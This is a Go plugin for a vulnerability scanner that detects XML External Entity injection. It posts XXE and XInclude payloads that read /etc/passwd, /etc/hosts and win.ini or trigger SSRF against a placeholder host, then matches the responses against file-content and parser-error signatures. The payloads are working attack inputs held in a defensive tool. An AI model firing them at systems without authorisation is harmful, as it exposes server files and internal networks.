// xxe_detector.go 实现 XXE (XML External Entity) 检测插件。
//
// 检测原理: 向疑似 XML 接口的端点发送包含外部实体定义的 XML payload
// (如 <!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>),
// 检查响应中是否包含被引用文件的内容特征(如 /etc/passwd 的 root:x:0:0: 行)。
//
// 同时尝试多种 XML 解析路径(POST body + Content-Type: application/xml/text/xml)
// 与 XInclude payload,提升命中率。
package plugins

import (
	"fmt"
	"net/http"

	"shadowless/backend/core/scanner"
	"shadowless/backend/types"
)

// XXEDetectorPlugin 是 XXE 检测插件。
type XXEDetectorPlugin struct{}

// xxeFileContentSignatures 是 XXE 文件读取成功后响应中的特征字符串。
var xxeFileContentSignatures = []string{
	// /etc/passwd
	"root:x:0:0:",
	"root:!:0:0:",
	"daemon:x:1:1:",
	"bin:x:2:2:",
	"nobody:x:65534:",
	// /etc/hosts
	"127.0.0.1 localhost",
	"::1 localhost",
	// /etc/hostname
	// Windows win.ini
	"[fonts]",
	"[extensions]",
	"for 16-bit app support",
	// /proc/self/environ
	"PATH=/",
	"USER=",
	"HOME=/",
	// /proc/version
	"Linux version",
}

// xxeErrorSignatures 是 XXE 解析错误/警告特征,反映服务端尝试解析外部实体。
var xxeErrorSignatures = []string{
	"ENTITY",
	"DOCTYPE",
	"XMLSyntaxError",
	"Premature end of data",
	"unbound namespace",
	"Failed to load external entity",
	"not allowed in DTD",
	"no protocol",
	"failed to load external",
	"XMLHttpRequest",
	"org.xml.sax",
	"SimpleXMLElement",
	"XML parser error",
}

// xxeContentTypes 是发送 XXE payload 时尝试的 Content-Type 列表。
var xxeContentTypes = []string{
	"application/xml",
	"text/xml",
	"application/atom+xml",
	"application/rss+xml",
}

// init 注册 XXE 检测插件。
func init() {
	Register(&XXEDetectorPlugin{})
}

// Name 返回插件唯一名称。
func (p *XXEDetectorPlugin) Name() string { return "xxe-detector" }

// Description 返回插件的可读描述。
func (p *XXEDetectorPlugin) Description() string {
	return "向 XML 接口发送 XXE payload,检查响应中是否包含被引用文件的内容或 XML 解析错误特征。"
}

// Category 返回插件分类。
func (p *XXEDetectorPlugin) Category() string { return "XXE" }

// Severity 返回默认严重等级。
func (p *XXEDetectorPlugin) Severity() types.Severity { return types.SeverityHigh }

// SupportedServices 返回支持的服务列表。
func (p *XXEDetectorPlugin) SupportedServices() []string { return []string{"http", "https"} }

// Check 对当前目标执行 XXE 检测。
func (p *XXEDetectorPlugin) Check(ctx *scanner.ScanContext) ([]types.Vulnerability, error) {
	if !supportsHTTP(ctx) {
		return nil, nil
	}
	payloads := p.selectPayloads()
	if len(payloads) == 0 {
		return nil, nil
	}
	logDebug(ctx, p.Name(), fmt.Sprintf("已加载 %d 条 XXE payload", len(payloads)))

	var vulns []types.Vulnerability
	seen := make(map[string]bool)

	for _, ct := range xxeContentTypes {
		if ctx.IsCancelled() {
			break
		}
		for _, payload := range payloads {
			if ctx.IsCancelled() {
				break
			}
			headers := map[string]string{
				"Accept":       "application/xml,text/xml;q=0.9",
				"Content-Type": ct,
			}
			resp, body, err := sendRequest(ctx, http.MethodPost, ctx.URL, payload, headers)
			if err != nil {
				logDebug(ctx, p.Name(), fmt.Sprintf("POST 请求失败 ct=%s: %v", ct, err))
				continue
			}
			// 优先:响应直接包含文件内容特征 → 高置信度漏洞。
			if containsAnyFold(body, xxeFileContentSignatures) {
				sig := fmt.Sprintf("file|%s|%s", ct, payload)
				if seen[sig] {
					continue
				}
				seen[sig] = true
				idx := indexOfAnyFold(body, xxeFileContentSignatures)
				snippet := ""
				if idx >= 0 {
					start := idx - 40
					if start < 0 {
						start = 0
					}
					end := idx + 120
					if end > len(body) {
						end = len(body)
					}
					snippet = truncateString(body[start:end], 200)
				}
				evidence := fmt.Sprintf("Content-Type %s 发送 XXE payload 后响应(状态码 %d)包含文件内容特征: %s",
					ct, resp.StatusCode, snippet)
				vulns = append(vulns, newVuln(ctx, p.Name(),
					"XXE 外部实体注入 (Content-Type: "+ct+")",
					"目标 XML 解析器解析了用户提供的 DOCTYPE 外部实体,可被利用读取服务端任意文件、探测内网或发起 SSRF。",
					evidence,
					fmt.Sprintf("POST %s\nContent-Type: %s\n%s", ctx.URL, ct, payload),
					truncateString(body, 500),
					"禁用 XML 解析器的 DTD 与外部实体加载(PHP: libxml_disable_entity_loader;Java: FEATURE_SECURE_PROCESSING;Python: defusedxml);使用 JSON 等无实体协议替代 XML。",
					types.SeverityHigh))
				continue
			}
			// 次优:响应包含 XML 解析错误且反映尝试加载外部实体 → 中危疑似漏洞。
			if containsAnyFold(body, xxeErrorSignatures) {
				sig := fmt.Sprintf("error|%s|%s", ct, payload)
				if seen[sig] {
					continue
				}
				seen[sig] = true
				idx := indexOfAnyFold(body, xxeErrorSignatures)
				snippet := ""
				if idx >= 0 {
					start := idx - 40
					if start < 0 {
						start = 0
					}
					end := idx + 120
					if end > len(body) {
						end = len(body)
					}
					snippet = truncateString(body[start:end], 200)
				}
				evidence := fmt.Sprintf("Content-Type %s 发送 XXE payload 后响应(状态码 %d)包含 XML 解析错误: %s",
					ct, resp.StatusCode, snippet)
				vulns = append(vulns, newVuln(ctx, p.Name(),
					"疑似 XXE 外部实体注入 (Content-Type: "+ct+")",
					"目标 XML 解析器在处理外部实体时返回了相关错误信息,提示解析器尝试加载了外部实体但失败;可能仍可被绕过利用。",
					evidence,
					fmt.Sprintf("POST %s\nContent-Type: %s\n%s", ctx.URL, ct, payload),
					truncateString(body, 500),
					"禁用 XML 解析器的 DTD 与外部实体加载;避免在错误响应中泄露解析器内部信息。",
					types.SeverityMedium))
			}
		}
	}
	return vulns, nil
}

// selectPayloads 从内嵌字典加载 XXE payload,失败时回退到内置集合。
func (p *XXEDetectorPlugin) selectPayloads() []string {
	loaded := getGenerator().GetPayloads("XXE")
	if len(loaded) == 0 {
		return p.fallbackPayloads()
	}
	// 去重并截断。
	seen := make(map[string]bool)
	out := make([]string, 0, len(loaded))
	for _, pl := range loaded {
		if seen[pl] {
			continue
		}
		seen[pl] = true
		out = append(out, pl)
		if len(out) >= 8 {
			break
		}
	}
	if len(out) == 0 {
		return p.fallbackPayloads()
	}
	return out
}

// fallbackPayloads 在内嵌字典不可用时使用的回退 payload。
func (p *XXEDetectorPlugin) fallbackPayloads() []string {
	return []string{
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///c:/windows/win.ini">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://ssrf-test.example.com/">]><foo>&xxe;</foo>`,
		`<?xml version="1.0"?><foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd"/></foo>`,
		`<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/hosts">]><foo>&xxe;</foo>`,
	}
}
